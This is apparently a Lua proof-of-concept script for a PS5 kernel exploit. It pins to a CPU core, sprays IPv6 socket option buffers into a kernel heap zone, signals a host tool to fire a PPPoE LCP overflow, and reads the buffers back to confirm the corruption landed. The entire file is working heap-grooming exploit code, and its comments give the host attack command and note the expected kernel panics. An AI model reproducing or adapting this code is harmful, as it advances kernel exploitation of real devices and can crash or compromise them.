-- N1 game-process spray + read-back (remote_lua_loader, PS5 Slim 14.00, pid 114, single PPPoE link).
--
-- Port of src/poc/n1_readback.js to the GAME process, which (unlike the cpuset-locked WebProcess)
-- can pin to cores 0..6 -> we line the pktopts-victim CPU up with the PPPoE-RX netisr CPU and the
-- N1 sppp_lcp_RCR overflow lands adjacently. Sequential lua (no ROP forwarding needed).
--
-- Sequence (one run):
--   1. cpuset_setaffinity -> pin this thread to PIN_CORE (sweep 0..6 to find the RX core).
--   2. spray SPRAY_N AF_INET6 socks; each: setsockopt(IPV6_PKTINFO,20B) [->pktopts+0x10, allocs the
--      0xd0 254-zone container] + setsockopt(IPV6_RTHDR,152B 0xA1) [->pktopts+0x70, 254-zone sub-buf].
--   3. sendto UDP 'N' to 10.64.0.1:9999 -> host leak.py --wait-udp fires the LCP overflow.
--   4. nanosleep ~6s (covers host pin-spam + set-magic + overflow).
--   5. getsockopt(IPV6_RTHDR) each sock -> look for the 03 04 c0 23 smear (overflow reached our zone).
--   6. report over BOTH the loader TCP (print) and a UDP summary to the host (whichever survives the link).
--
-- SAFE vs PANIC: a hit on an RTHDR sub-buffer just smears bytes -> getsockopt reads cleanly (smear visible).
-- A hit on a container's +0x70 pointer -> getsockopt derefs garbage -> PANIC. ~50/50 in-zone; a panic
-- still proves the overflow reached our zone on this core. Link SURVIVES + smear = clean adjacency win.
--
-- EDIT PIN_CORE per run for the sweep. Host: sudo python3 pppoe/leak.py --inject --wait-udp 9999 --m-tail 60 --leak-buf1 0x7f --pin 2000
-- Run: python3 send_lua.py <console-ppp0-ip> 9026 n1_game_spray.lua

syscall.resolve({
  getpid = 20, socket = 97, setsockopt = 105, getsockopt = 0x76,
  sendto = 0x85, nanosleep = 240, close = 6, cpuset_setaffinity = 0x1e8,
})

local PIN_CORE   = 0          -- sweep 0..6
local SPRAY_N    = 32
local AF_INET, AF_INET6, SOCK_DGRAM = 2, 0x1c, 2
local IPPROTO_IPV6, IPV6_PKTINFO, IPV6_RTHDR = 41, 46, 51
local RTHDR_LEN, PKTINFO_LEN = 152, 20
local SENTINEL = 0xa1
local OUTCAP = 0x60
local HOST = { 10, 64, 0, 1 }
local SIG_PORT = 9999
local CPU_LEVEL_WHICH, CPU_WHICH_TID, CPUSET_SIZE = 3, 1, 16

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function u8(p) return num(memory.read_byte(p)) end

local function sockaddr_in(ip, port)
  local sa = memory.alloc(16); zero(sa, 16)
  memory.write_byte(sa + 0, 16)                       -- sin_len
  memory.write_byte(sa + 1, AF_INET)                  -- sin_family
  memory.write_byte(sa + 2, bit32.band(bit32.rshift(port, 8), 0xff))
  memory.write_byte(sa + 3, bit32.band(port, 0xff))
  for i = 1, 4 do memory.write_byte(sa + 3 + i, ip[i]) end
  return sa
end

function main()
  print("[N1G] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION) .. " pin_core=" .. PIN_CORE)

  -- 1. pin to PIN_CORE
  local mask = memory.alloc(CPUSET_SIZE); zero(mask, CPUSET_SIZE)
  memory.write_byte(mask + math.floor(PIN_CORE / 8), bit32.lshift(1, PIN_CORE % 8))
  local pr = num(syscall.cpuset_setaffinity(CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, mask))
  print("[N1G] pin ret=" .. pr .. (pr ~= 0 and (" err=" .. errstr()) or ""))
  if pr ~= 0 then print("[N1G] pin FAILED -> abort (adjacency impossible)"); return end

  -- template option buffers (reused across sockets)
  local rthdr = memory.alloc(RTHDR_LEN)
  for i = 0, RTHDR_LEN - 1 do memory.write_byte(rthdr + i, i >= 8 and SENTINEL or 0) end
  memory.write_byte(rthdr + 1, 18); memory.write_byte(rthdr + 2, 0); memory.write_byte(rthdr + 3, 9)
  local pktinfo = memory.alloc(PKTINFO_LEN); zero(pktinfo, PKTINFO_LEN)
  for i = 0, 15 do memory.write_byte(pktinfo + i, 0xb2) end
  memory.write_dword(pktinfo + 16, 0)  -- ifindex=0

  -- 2. spray containers
  local fds, full = {}, 0
  for _ = 1, SPRAY_N do
    local s = num(syscall.socket(AF_INET6, SOCK_DGRAM, 0))
    if s >= 0 and s < 0x10000 then
      local a = num(syscall.setsockopt(s, IPPROTO_IPV6, IPV6_PKTINFO, pktinfo, PKTINFO_LEN))
      local b = num(syscall.setsockopt(s, IPPROTO_IPV6, IPV6_RTHDR, rthdr, RTHDR_LEN))
      fds[#fds + 1] = s
      if a == 0 and b == 0 then full = full + 1 end
    end
  end
  print(string.format("[N1G] sprayed=%d full-ok=%d (254-zone PKTINFO+RTHDR containers)", #fds, full))
  if #fds == 0 then print("[N1G] no victims -> abort"); return end

  -- 3. signal host to fire the overflow
  local usock = num(syscall.socket(AF_INET, SOCK_DGRAM, 0))
  local sa = sockaddr_in(HOST, SIG_PORT)
  local sig1 = memory.alloc(1); memory.write_byte(sig1, 0x4e) -- 'N'
  local ssig = num(syscall.sendto(usock, sig1, 1, 0, sa, 16))
  print("[N1G] signal sendto ret=" .. ssig .. " -> host fires overflow now")

  -- 4. wait for the overflow to land
  local ts = memory.alloc(0x10); memory.write_qword(ts, 6); memory.write_qword(ts + 8, 0)
  syscall.nanosleep(ts, 0)

  -- 5. read back each victim's RTHDR
  local outbuf = memory.alloc(SPRAY_N * OUTCAP); zero(outbuf, SPRAY_N * OUTCAP)
  local outlen = memory.alloc(SPRAY_N * 4)
  local hits, firstSmear, firstChanged = 0, -1, -1
  for m = 1, #fds do
    local base = outbuf + (m - 1) * OUTCAP
    local lp = outlen + (m - 1) * 4; memory.write_dword(lp, OUTCAP)
    local r = num(syscall.getsockopt(fds[m], IPPROTO_IPV6, IPV6_RTHDR, base, lp))
    local len = num(memory.read_dword(lp))
    local changed, smear = false, false
    local lim = math.min(len, OUTCAP)
    for i = 4, lim - 1 do
      if u8(base + i) ~= SENTINEL then changed = true end
      if u8(base + i) == 0x03 and u8(base + i + 1) == 0x04 and u8(base + i + 2) == 0xc0 and u8(base + i + 3) == 0x23 then smear = true end
    end
    if r ~= 0 or len ~= OUTCAP or changed then
      hits = hits + 1
      if firstChanged < 0 then firstChanged = m - 1 end
      if smear and firstSmear < 0 then firstSmear = m - 1 end
    end
  end

  -- 6. report (TCP print + UDP summary)
  local show = firstSmear >= 0 and firstSmear or firstChanged
  local hex = ""
  if show >= 0 then
    for i = 0, math.min(OUTCAP, 0x40) - 1 do hex = hex .. string.format("%02x", u8(outbuf + show * OUTCAP + i)) end
  end
  local summary = string.format("N1G core=%d hits=%d/%d firstChanged=%d firstSmear=%d", PIN_CORE, hits, #fds, firstChanged, firstSmear)
  print("[N1G] " .. summary)
  if show >= 0 then print("[N1G] bytes[" .. show .. "]=" .. hex) end
  print("[N1G] VERDICT " .. (hits > 0 and "OVERFLOW HIT OUR 254-ZONE on this core (adjacency win)" or "no change -- missed; try another PIN_CORE"))

  -- UDP summary to host (survives if link alive)
  local sp = sockaddr_in(HOST, SIG_PORT)
  local sb = memory.alloc(#summary + 1)
  for i = 1, #summary do memory.write_byte(sb + i - 1, summary:byte(i)) end
  syscall.sendto(usock, sb, #summary, 0, sp, 16)
  syscall.close(usock)
end

main()
